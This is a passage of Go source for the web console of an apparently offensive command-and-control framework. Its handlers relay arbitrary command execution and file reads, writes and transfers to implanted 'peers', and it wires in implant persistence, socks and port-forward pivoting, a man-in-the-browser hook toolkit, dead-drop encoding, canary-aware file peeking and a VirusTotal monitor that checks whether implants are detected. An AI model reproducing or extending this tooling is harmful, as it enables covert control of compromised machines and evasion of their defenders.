		peerID := r.URL.Query().Get("id")
		path := r.URL.Query().Get("path")
		if peerID == "" || path == "" {
			http.Error(w, `{"error":"missing id or path parameter"}`, 400)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		cmdID, err := client.Send("send", peerID, "cd "+path)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "send failed: " + err.Error()})
			return
		}
		if cmdID == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
			return
		}
		resp, err := client.WaitAsync(cmdID, 10*time.Second)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "timeout"})
			return
		}
		json.NewEncoder(w).Encode(map[string]string{"result": strings.TrimSpace(resp)})
	})
	mux.HandleFunc("/api/mkdir", func(w http.ResponseWriter, r *http.Request) {
		peerID := r.URL.Query().Get("id")
		path := r.URL.Query().Get("path")
		if peerID == "" || path == "" {
			http.Error(w, `{"error":"missing id or path parameter"}`, 400)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		if peerID == controllerFSNode {
			if err := os.MkdirAll(path, 0o755); err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
				return
			}
			json.NewEncoder(w).Encode(map[string]string{"result": "created " + path})
			return
		}
		cmdID, err := client.Send("send", peerID, "mkdir "+path)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "send failed: " + err.Error()})
			return
		}
		if cmdID == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
			return
		}
		resp, err := client.WaitAsync(cmdID, 10*time.Second)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "timeout"})
			return
		}
		json.NewEncoder(w).Encode(map[string]string{"result": strings.TrimSpace(resp)})
	})
	// /api/writefile — create (or overwrite) a file with operator-supplied text
	// content. Controller target writes straight to the operator's own FS; a peer
	// target reuses the upload relay (stage the bytes on the daemon-local FS, then
	// `send <peer> upload <tmp> <remote>`), so no new rascal command is required.
	mux.HandleFunc("/api/writefile", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method != http.MethodPost {
			json.NewEncoder(w).Encode(map[string]string{"error": "POST required"})
			return
		}
		var body struct {
			ID      string `json:"id"`
			Path    string `json:"path"`
			Content string `json:"content"`
		}
		// Cap the request body at 32 MiB, mirroring /api/upload's in-memory portion.
		if err := json.NewDecoder(io.LimitReader(r.Body, 32<<20)).Decode(&body); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "invalid JSON body: " + err.Error()})
			return
		}
		if body.ID == "" || body.Path == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "missing id or path"})
			return
		}

		// Controller target: write straight to the operator's own filesystem.
		if body.ID == controllerFSNode {
			if err := os.WriteFile(body.Path, []byte(body.Content), 0o644); err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": "write failed: " + err.Error()})
				return
			}
			json.NewEncoder(w).Encode(map[string]string{"result": fmt.Sprintf("Wrote %d bytes -> %s", len(body.Content), body.Path)})
			return
		}

		// Remote destination: the wire command protocol splits args on whitespace
		// (strings.Fields), so a path containing a space would corrupt the command —
		// reject it up front rather than silently truncating.
		if strings.ContainsAny(body.Path, " \t") {
			json.NewEncoder(w).Encode(map[string]string{"error": "path contains whitespace, which the transfer protocol cannot represent"})
			return
		}

		// Stage the bytes on the daemon-local FS; the target fetches this path.
		tmpFile := fmt.Sprintf("%s/.xfer-write-%d", os.TempDir(), time.Now().UnixNano())
		if err := os.WriteFile(tmpFile, []byte(body.Content), 0o600); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "stage failed: " + err.Error()})
			return
		}
		defer os.Remove(tmpFile)

		cmdID, err := client.Send("send", body.ID, fmt.Sprintf("upload %s %s", tmpFile, body.Path))
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "send failed: " + err.Error()})
			return
		}
		if cmdID == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
			return
		}
		resp, err := client.WaitAsync(cmdID, 120*time.Second)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "write timeout"})
			return
		}
		json.NewEncoder(w).Encode(map[string]string{"result": strings.TrimSpace(resp)})
	})

	// /api/peek — fetch a bounded byte prefix of a file for client-side header /
	// hex / honeypot analysis. This is the ONLY byte-reading browser endpoint; it
	// is intentionally capped (default 4 KB, hard max 64 KB) because reading a
	// canary/honeyfile is itself the tripwire. The frontend gates every peer peek
	// behind an explicit "this read may trip a canary" confirmation. The
	// Controller (operator) node reads locally and freely.
	mux.HandleFunc("/api/peek", func(w http.ResponseWriter, r *http.Request) {
		peerID := r.URL.Query().Get("id")
		path := r.URL.Query().Get("path")
		if peerID == "" || path == "" {
			http.Error(w, `{"error":"missing id or path parameter"}`, 400)
			return
		}
		n := 4096
		if b := r.URL.Query().Get("bytes"); b != "" {
			if v, err := strconv.Atoi(b); err == nil && v > 0 {
				n = v
			}
		}
		if n > 64*1024 {
			n = 64 * 1024
		}
		w.Header().Set("Content-Type", "application/json")
		if peerID == controllerFSNode {
			res, err := localPeek(path, n)
			if err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
				return
			}
			json.NewEncoder(w).Encode(res)
			return
		}
		cmdID, err := client.Send("send", peerID, fmt.Sprintf("peek %s %d", path, n))
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "send failed: " + err.Error()})
			return
		}
		if cmdID == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
			return
		}
		resp, err := client.WaitAsync(cmdID, 15*time.Second)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "timeout"})
			return
		}
		// The peer returns either the PeekResult JSON or an "error: ..." string.
		if strings.HasPrefix(resp, "error:") {
			json.NewEncoder(w).Encode(map[string]string{"error": strings.TrimSpace(strings.TrimPrefix(resp, "error:"))})
			return
		}
		w.Write([]byte(resp))
	})
	mux.HandleFunc("/api/copy", func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			SrcID   string `json:"srcId"`
			SrcPath string `json:"srcPath"`
			DstID   string `json:"dstId"`
			DstPath string `json:"dstPath"`
		}
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			http.Error(w, `{"error":"invalid request body"}`, 400)
			return
		}
		if req.SrcID == "" || req.DstID == "" || req.SrcPath == "" || req.DstPath == "" {
			http.Error(w, `{"error":"missing srcId, dstId, srcPath, or dstPath"}`, 400)
			return
		}
		w.Header().Set("Content-Type", "application/json")

		// Controller-aware fast paths. The relay temp file already lives on the
		// operator daemon's FS (== the controller's FS), so when a side is the
		// controller we can skip the corresponding transfer step and read/write
		// its path directly.
		srcIsCtrl := req.SrcID == controllerFSNode
		dstIsCtrl := req.DstID == controllerFSNode
		switch {
		case srcIsCtrl && dstIsCtrl:
			// Pure local copy on the operator's own filesystem.
			in, err := os.Open(req.SrcPath)
			if err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": "open src failed: " + err.Error()})
				return
			}
			defer in.Close()
			out, err := os.Create(req.DstPath)
			if err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": "create dst failed: " + err.Error()})
				return
			}
			n, cErr := io.Copy(out, in)
			out.Close()
			if cErr != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": "copy failed: " + cErr.Error()})
				return
			}
			json.NewEncoder(w).Encode(map[string]string{"result": fmt.Sprintf("Copied %d bytes -> %s", n, req.DstPath)})
			return
		case srcIsCtrl:
			// Src file is already on the controller/daemon FS: the dst peer FETCHes
			// it directly. No download step.
			cmdID, err := client.Send("send", req.DstID, fmt.Sprintf("upload %s %s", req.SrcPath, req.DstPath))
			if err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": "upload failed: " + err.Error()})
				return
			}
			if cmdID == "" {
				json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
				return
			}
			resp, err := client.WaitAsync(cmdID, 120*time.Second)
			if err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": "upload timeout"})
				return
			}
			json.NewEncoder(w).Encode(map[string]string{"result": strings.TrimSpace(resp)})
			return
		case dstIsCtrl:
			// Dst is the controller/daemon FS: the src peer SAVEs straight to the
			// final path. No upload step.
			cmdID, err := client.Send("send", req.SrcID, fmt.Sprintf("download %s %s", req.SrcPath, req.DstPath))
			if err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": "download failed: " + err.Error()})
				return
			}
			if cmdID == "" {
				json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
				return
			}
			resp, err := client.WaitAsync(cmdID, 120*time.Second)
			if err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": "download timeout"})
				return
			}
			json.NewEncoder(w).Encode(map[string]string{"result": strings.TrimSpace(resp)})
			return
		}

		tmpFile := fmt.Sprintf("%s/.xfer-%d", os.TempDir(), time.Now().UnixNano())
		defer os.Remove(tmpFile)

		// Step 1: download from source peer to temp file on agent
		cmdID, err := client.Send("send", req.SrcID, fmt.Sprintf("download %s %s", req.SrcPath, tmpFile))
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "download failed: " + err.Error()})
			return
		}
		if cmdID == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
			return
		}
		resp, err := client.WaitAsync(cmdID, 60*time.Second)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "download timeout"})
			return
		}
		// The agent replies with "error: ..." on a FAILED download without WaitAsync
		// itself erroring (it got a response, just not the one that was asked for) —
		// same convention checked two handlers up. Without this check a failed
		// download silently proceeds to the upload step against a tmpFile that was
		// never written, and the operator sees a misleading "upload failed" instead
		// of the real cause.
		if strings.HasPrefix(resp, "error:") {
			json.NewEncoder(w).Encode(map[string]string{"error": "download failed: " + strings.TrimSpace(strings.TrimPrefix(resp, "error:"))})
			return
		}

		// Step 2: upload from agent temp file to destination peer
		cmdID, err = client.Send("send", req.DstID, fmt.Sprintf("upload %s %s", tmpFile, req.DstPath))
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "upload failed: " + err.Error()})
			return
		}
		if cmdID == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
			return
		}
		resp, err = client.WaitAsync(cmdID, 60*time.Second)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "upload timeout"})
			return
		}
		json.NewEncoder(w).Encode(map[string]string{"result": strings.TrimSpace(resp)})
	})

	// /api/upload — stage an operator-local (browser-selected) file onto the
	// operator daemon's filesystem, then have the target peer FETCH it via the
	// file-transfer protocol. Same relay assumption as /api/copy: the controller
	// and the operator daemon share a filesystem (they co-reside in the operator
	// container / on the same host behind the IPC socket).
	mux.HandleFunc("/api/upload", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method != http.MethodPost {
			json.NewEncoder(w).Encode(map[string]string{"error": "POST required"})
			return
		}
		// Cap the in-memory portion at 32 MiB; larger uploads spill to temp files.
		if err := r.ParseMultipartForm(32 << 20); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "invalid multipart form: " + err.Error()})
			return
		}
		peerID := r.FormValue("id")
		destDir := r.FormValue("path")
		if peerID == "" || destDir == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "missing id or path"})
			return
		}
		file, hdr, err := r.FormFile("file")
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "missing file: " + err.Error()})
			return
		}
		defer file.Close()

		// Controller target: write straight to the operator's own filesystem — no
		// mesh command, no whitespace restriction.
		if peerID == controllerFSNode {
			dest := strings.TrimRight(destDir, "/") + "/" + path.Base(hdr.Filename)
			out, err := os.Create(dest)
			if err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": "create failed: " + err.Error()})
				return
			}
			n, cErr := io.Copy(out, file)
			out.Close()
			if cErr != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": "write failed: " + cErr.Error()})
				return
			}
			json.NewEncoder(w).Encode(map[string]string{"result": fmt.Sprintf("Upload complete: %d bytes -> %s", n, dest)})
			return
		}

		// Remote destination = dir + uploaded base name (forward-slash mesh paths).
		// The wire command protocol splits args on whitespace (strings.Fields), so a
		// path containing a space would corrupt the command — reject it up front
		// rather than silently truncating.
		remotePath := strings.TrimRight(destDir, "/") + "/" + path.Base(hdr.Filename)
		if strings.ContainsAny(remotePath, " \t") {
			json.NewEncoder(w).Encode(map[string]string{"error": "path/filename contains whitespace, which the transfer protocol cannot represent"})
			return
		}

		// Stage the bytes on the daemon-local FS; the target fetches this path.
		tmpFile := fmt.Sprintf("%s/.xfer-up-%d", os.TempDir(), time.Now().UnixNano())
		out, err := os.Create(tmpFile)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "stage failed: " + err.Error()})
			return
		}
		if _, err := io.Copy(out, file); err != nil {
			out.Close()
			os.Remove(tmpFile)
			json.NewEncoder(w).Encode(map[string]string{"error": "stage write failed: " + err.Error()})
			return
		}
		out.Close()
		defer os.Remove(tmpFile)

		cmdID, err := client.Send("send", peerID, fmt.Sprintf("upload %s %s", tmpFile, remotePath))
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "send failed: " + err.Error()})
			return
		}
		if cmdID == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
			return
		}
		resp, err := client.WaitAsync(cmdID, 120*time.Second)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "upload timeout"})
			return
		}
		json.NewEncoder(w).Encode(map[string]string{"result": strings.TrimSpace(resp)})
	})

	// /api/download — have the target peer SAVE (stream) a remote file to the
	// operator daemon's filesystem, then serve those staged bytes to the browser
	// as an attachment. Mirror of /api/upload; same shared-FS relay assumption.
	mux.HandleFunc("/api/download", func(w http.ResponseWriter, r *http.Request) {
		peerID := r.URL.Query().Get("id")
		remotePath := r.URL.Query().Get("path")
		if peerID == "" || remotePath == "" {
			http.Error(w, `{"error":"missing id or path parameter"}`, 400)
			return
		}

		// Controller target: serve the operator's own file directly — no mesh
		// command, no whitespace restriction.
		if peerID == controllerFSNode {
			f, err := os.Open(remotePath)
			if err != nil {
				http.Error(w, `{"error":"open failed: `+err.Error()+`"}`, 404)
				return
			}
			defer f.Close()
			info, _ := f.Stat()
			if info != nil && info.IsDir() {
				http.Error(w, `{"error":"path is a directory"}`, 400)
				return
			}
			w.Header().Set("Content-Type", "application/octet-stream")
			w.Header().Set("Content-Disposition", `attachment; filename="`+path.Base(remotePath)+`"`)
			if info != nil {
				w.Header().Set("Content-Length", strconv.FormatInt(info.Size(), 10))
			}
			io.Copy(w, f)
			return
		}

		if strings.ContainsAny(remotePath, " \t") {
			http.Error(w, `{"error":"path contains whitespace, which the transfer protocol cannot represent"}`, 400)
			return
		}

		tmpFile := fmt.Sprintf("%s/.xfer-dn-%d", os.TempDir(), time.Now().UnixNano())
		defer os.Remove(tmpFile)

		cmdID, err := client.Send("send", peerID, fmt.Sprintf("download %s %s", remotePath, tmpFile))
		if err != nil {
			http.Error(w, `{"error":"send failed: `+err.Error()+`"}`, 500)
			return
		}
		if cmdID == "" {
			http.Error(w, `{"error":"not signed in or command rejected"}`, 403)
			return
		}
		if _, err := client.WaitAsync(cmdID, 120*time.Second); err != nil {
			http.Error(w, `{"error":"download timeout"}`, 504)
			return
		}

		f, err := os.Open(tmpFile)
		if err != nil {
			http.Error(w, `{"error":"transfer produced no file (peer path missing or unreadable?)"}`, 502)
			return
		}
		defer f.Close()
		info, _ := f.Stat()

		w.Header().Set("Content-Type", "application/octet-stream")
		w.Header().Set("Content-Disposition", `attachment; filename="`+path.Base(remotePath)+`"`)
		if info != nil {
			w.Header().Set("Content-Length", strconv.FormatInt(info.Size(), 10))
		}
		io.Copy(w, f)
	})

	mux.HandleFunc("/api/auth-status", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		// Try sending a harmless command that requires signing to check auth state
		resp, _ := client.Send("auth-status")
		signed := resp == "signed"
		json.NewEncoder(w).Encode(map[string]bool{"signed": signed})
	})

	// ── Operator chat + presence (multi-operator collaboration, pkg/opchat) ──
	// GET  polls the current chat log + presence roster (daemon returns raw JSON).
	// POST {"text": "..."} sends a message; only a signed-in operator can post.
	mux.HandleFunc("/api/chat", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method == http.MethodPost {
			var body struct {
				Text string `json:"text"`
			}
			if err := json.NewDecoder(io.LimitReader(r.Body, 1<<16)).Decode(&body); err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": "invalid JSON: " + err.Error()})
				return
			}
			if strings.TrimSpace(body.Text) == "" {
				json.NewEncoder(w).Encode(map[string]string{"error": "empty message"})
				return
			}
			resp, err := client.Send("chat-send", body.Text)
			if err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
				return
			}
			if strings.HasPrefix(resp, "error:") {
				json.NewEncoder(w).Encode(map[string]string{"error": strings.TrimSpace(strings.TrimPrefix(resp, "error:"))})
				return
			}
			json.NewEncoder(w).Encode(map[string]string{"status": resp})
			return
		}
		// GET: pass the daemon's snapshot JSON straight through.
		resp, err := client.Send("chat-poll")
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		w.Write([]byte(resp))
	})

	// ── BlueCheck: rascal-hash / VirusTotal burn monitor ───────────────────
	// GET returns the current status (secrets masked). VT_API_KEY is env-only and
	// is never accepted or returned here — only a vt_configured boolean.
	mux.HandleFunc("/api/bluecheck", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if blueCheck == nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "bluecheck unavailable"})
			return
		}
		json.NewEncoder(w).Encode(blueCheck.Status())
	})

	// POST updates the mutable config (enabled/interval/tier/rate/dirs/hashes/webhooks).
	mux.HandleFunc("/api/bluecheck/config", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if blueCheck == nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "bluecheck unavailable"})
			return
		}
		if r.Method != http.MethodPost {
			json.NewEncoder(w).Encode(map[string]string{"error": "POST required"})
			return
		}
		var cfg bluecheck.Config
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&cfg); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "invalid JSON: " + err.Error()})
			return
		}
		if err := blueCheck.UpdateConfig(cfg); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		json.NewEncoder(w).Encode(blueCheck.Status())
	})

	// POST forces an immediate scan + VT recheck (respecting rate limits).
	mux.HandleFunc("/api/bluecheck/check", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if blueCheck == nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "bluecheck unavailable"})
			return
		}
		ctx, cancel := context.WithTimeout(r.Context(), 90*time.Second)
		defer cancel()
		json.NewEncoder(w).Encode(blueCheck.CheckNow(ctx))
	})

	// POST sends a test notification to every configured/env webhook.
	mux.HandleFunc("/api/bluecheck/test-webhook", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if blueCheck == nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "bluecheck unavailable"})
			return
		}
		ctx, cancel := context.WithTimeout(r.Context(), 30*time.Second)
		defer cancel()
		json.NewEncoder(w).Encode(map[string][]string{"results": blueCheck.TestWebhooks(ctx)})
	})

	// The REAL RDP viewer: pkg/rdp speaks the protocol (X.224, CredSSP/NLA, MCS,
	// capability exchange, interleaved-RLE bitmaps) and pkg/rdpclient renders it
	// in the browser.
	//
	// IT IS A SEPARATE ROUTE FROM THE SCREEN VIEWER ON PURPOSE. The old "RDP
	// Viewer" card streams screenshots and injects synthetic input (through a
	// BOF now, PowerShell only on a rascal built without the bof capability); it
	// speaks no RDP and its package comment says so. Two routes, two honest
	// names, so an operator can tell which one they are looking at.
	//
	// RunLocal is what lets the viewer reach a host only a PEER can see: it
	// opens `forward start <target> <peer> --port any` on the operator's own
	// rascal and dials the local port. The controller owns that exchange because
	// it is not a mesh node itself — and because the audit entry lives there.
	rdpViewer := rdpclient.NewHandler(rdpclient.Config{RunLocal: runOperatorLocal})
	mux.HandleFunc("/rdpview", rdpclient.Page())
	mux.HandleFunc("/ws/rdp", rdpViewer.ServeWS)

	mux.HandleFunc("/api/exec", func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			ID      string `json:"id"`
			Command string `json:"command"`
			Timeout int    `json:"timeout"`
		}
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			http.Error(w, `{"error":"invalid request body"}`, 400)
			return
		}
		w.Header().Set("Content-Type", "application/json")

		if req.Command == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "empty command"})
			return
		}

		timeout := 15 * time.Second
		if req.Timeout > 0 {
			timeout = time.Duration(req.Timeout) * time.Second
		}

		// `forward` and `socks` ALWAYS run on the OPERATOR's own rascal, whatever
		// peer tab is open.
		//
		// WHY THIS INTERCEPT EXISTS. This dispatch is separate from the terminal
		// REPL's, and it had no notion of a local command: with a peer selected it
		// sent everything to that peer. A rascal registers both commands, so the
		// send SUCCEEDED and reported a listener — on the far side, bound to the
		// peer's own 127.0.0.1, where the operator cannot reach it. The console
		// would have said "forward: 127.0.0.1:33389 → 10.0.0.5:3389" and mstsc
		// would have found nothing listening. With no peer selected it was the
		// other failure, "global command not recognized or peer ID required", for
		// a command that needs no peer.
		//
		// The selected peer is used as the default EXIT instead, which is what it
		// means here and matches `socks start` in the terminal REPL.
		if isLocalOnlyCommand(req.Command) {
			name := strings.Fields(req.Command)[0]
			localID, _ := client.Send("id")
			if localID == "" {
				json.NewEncoder(w).Encode(map[string]string{"error": "cannot reach the local rascal, which is where " + name + " has to run"})
				return
			}
			localCmd, lcerr := localOperatorCommand(req.Command, req.ID)
			if lcerr != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": lcerr.Error()})
				return
			}
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, "local", localCmd, "")
			}
			lcid, lerr := client.Send("send", localID, localCmd)
			if lerr != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": lerr.Error()})
				return
			}
			if lcid == "" {
				json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
				return
			}
			lresp, lwerr := client.WaitAsync(lcid, timeout)
			if lwerr != nil {
				if lwerr.Error() == "timeout" {
					json.NewEncoder(w).Encode(map[string]string{"output": "[cmd:" + lcid + "] " + name + " command sent.", "cmdId": lcid})
				} else {
					json.NewEncoder(w).Encode(map[string]string{"error": lwerr.Error()})
				}
				return
			}
			json.NewEncoder(w).Encode(map[string]string{"output": lresp})
			return
		}

		// rly step: the GUIDED relay surface. Controller-side like `notes` further
		// down and never relayed to the agent — the agent has no `step` verb and
		// would answer with a usage error, while the browser's TAB completion
		// offers the subcommand (subcommandTable and the page's copy of it are
		// held equal by a test). Same engine and same renderer as the terminal
		// REPL's, so the two consoles cannot disagree about a step.
		//
		// IT SITS ABOVE THE no-peer SWITCH, not with the other peer-command
		// intercepts, for the reason the REPL's copy gives: step 1 IS choosing
		// the peer, so a sequence that could not be opened without one already
		// chosen would contradict its own first decision. With no peer tab open
		// req.ID is empty, `rly step 1 .` refuses with its own message naming
		// `use`, and `rly step 1 <peerID>` works outright.
		if pf := strings.Fields(req.Command); len(pf) >= 2 && pf[0] == "rly" && pf[1] == "step" {
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, req.ID, redactCommandForQueue(req.Command), "")
			}
			out, serr := rlyGuide.run(req.ID, pf[1:], replRlyPeerRead)
			if serr != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": serr.Error()})
				return
			}
			json.NewEncoder(w).Encode(map[string]interface{}{"output": webText(out), "type": "text"})
			return
		}

		// persist: the catalogue-driven host-persistence lifecycle has its own
		// console-side dispatch (controller/persist_ops.go), reached from the
		// REPL's `case "persist":` in repl.go — this /api/exec had NO case for
		// it at all (Ruling R75), so `persist install` typed here fell straight
		// through to the generic peer dispatch below and landed, as a raw
		// string, on the implant's LEGACY one-technique-per-OS install, writing
		// no ledger row.
		//
		// Checked here rather than inside the `req.ID == ""` block below:
		// `ledger`, `verify-callback`, bare `persist` and `persist help` need
		// NO peer at all (Ruling R57) and must still work when req.ID == "" —
		// placed after that block, this check would never run for them, since
		// the block's own default case answers "global command not recognized
		// or peer ID required" and returns before reaching anything below it
		// (measured against the live demo: a bare `persist ledger` with no
		// peer tab open got exactly that error until this moved here). Peer:
		// install/remove/reconfigure/discover genuinely need one, and the peer
		// this request means is THIS request's req.ID — the web console's OWN
		// peer selection — never the REPL's package-level `selectedPeer`
		// (Ruling R80; the two are independent and must not be conflated, or a
		// web request could silently act on whatever host the REPL happens to
		// have selected).
		//
		// runPersistWebOp only claims the console-side lifecycle verbs; it
		// reports handled=false for the legacy implant-side passthrough
		// (probe/status/apply/revert/verify/probe-locator/scan/facts) and
		// anything unrecognised, and execution falls through to the ordinary
		// peer dispatch below for those — unchanged from before this existed.
		if pf := strings.Fields(req.Command); len(pf) >= 1 && pf[0] == "persist" {
			out, handled, perr := runPersistWebOp(client, req.ID, pf[1:])
			if handled {
				if perr != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": perr.Error()})
					return
				}
				json.NewEncoder(w).Encode(map[string]interface{}{"output": webText(out), "type": "text"})
				return
			}
		}

		// Global commands (no peer needed)
		if req.ID == "" {
			switch strings.Fields(req.Command)[0] {
			case "peers":
				resp, err := client.Send("peerlist")
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				json.NewEncoder(w).Encode(map[string]interface{}{"output": resp, "type": "json"})
				return
			case "id":
				resp, _ := client.Send("id")
				json.NewEncoder(w).Encode(map[string]string{"output": resp})
				return
			case "operator", "op":
				parts := strings.Fields(req.Command)
				json.NewEncoder(w).Encode(map[string]string{"output": operatorTextReport(parts[1:])})
				return
			case "stealth-status":
				report, _ := stealthStatusReport()
				json.NewEncoder(w).Encode(map[string]string{"output": report})
				return
			case "notes":
				// Global notes = list all annotations (peer-scoped set handled below).
				json.NewEncoder(w).Encode(map[string]string{"output": notesReport("")})
				return
			case "radar":
				resp, err := client.Send("radar", "3s")
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				json.NewEncoder(w).Encode(map[string]interface{}{"output": resp, "type": "json"})
				return
			case "cache", "transfers":
				// Operator-local ledger of BOFs this controller sent to peers this
				// session. An optional arg (or nothing) filters by peer.
				filter := ""
				if f := strings.Fields(req.Command); len(f) > 1 {
					filter = f[1]
				}
				json.NewEncoder(w).Encode(map[string]string{"output": xferLedger.Format(filter)})
				return
			case "deaddrop-encode":
				parts := strings.Fields(req.Command)
				if len(parts) < 3 {
					json.NewEncoder(w).Encode(map[string]string{"error": "Usage: deaddrop-encode <ttl> <multiaddr> [multiaddr...]"})
					return
				}
				psk := os.Getenv("MESH_PSK")
				if psk == "" {
					json.NewEncoder(w).Encode(map[string]string{"error": "MESH_PSK not set"})
					return
				}
				ttl, err := time.ParseDuration(parts[1])
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": "invalid ttl: " + err.Error()})
					return
				}
				blob, err := discovery.EncodeDrop(psk, parts[2:], ttl)
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				output := blob + "\n\nLoTS placement (--deaddrop-lots):\n" + discovery.LoTSWrap(psk, blob)
				json.NewEncoder(w).Encode(map[string]interface{}{"output": webText(output), "type": "text"})
				return
			case "rotate-psk":
				parts := strings.Fields(req.Command)
				grace := "60s"
				if len(parts) > 1 {
					grace = parts[1]
				}
				resp, err := client.Send("rotate-psk", grace)
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				rp := strings.SplitN(resp, "\t", 3)
				if len(rp) != 3 || rp[0] != "rotated" {
					json.NewEncoder(w).Encode(map[string]string{"error": strings.TrimPrefix(resp, "error: ")})
					return
				}
				output := "Mesh PSK rotated (grace " + rp[2] + ").\n\nNew mesh PSK (update $MESH_PSK; re-provision offline/cold-start agents):\n" + rp[1] +
					"\n\nScope: application-layer wire key only — pnet/topic/protocol-ID/DHT unchanged (rotating those needs a mesh rebuild)."
				json.NewEncoder(w).Encode(map[string]interface{}{"output": webText(output), "type": "text"})
				return
			case "hook":
				// Man-in-the-browser toolkit (pkg/browserhook). The listener lives in
				// THIS process, so starting it from the console keeps it alive for as
				// long as the controller runs — unlike a piped REPL invocation.
				parts := strings.Fields(req.Command)
				out, err := runHookOp(parts[1:])
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				json.NewEncoder(w).Encode(map[string]interface{}{"output": webText(out), "type": "text"})
				return
			case "lots":
				parts := strings.Fields(req.Command)
				out, err := runLotsOp(parts[1:])
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				json.NewEncoder(w).Encode(map[string]interface{}{"output": webText(out), "type": "text"})
				return
			case "teams":
				parts := strings.Fields(req.Command)
				out, err := runTeams(parts[1:])
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				json.NewEncoder(w).Encode(map[string]interface{}{"output": webText(out), "type": "text"})
				return
			case "teams-setup":
				parts := strings.Fields(req.Command)
				out, err := runTeamsSetup(parts[1:])
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
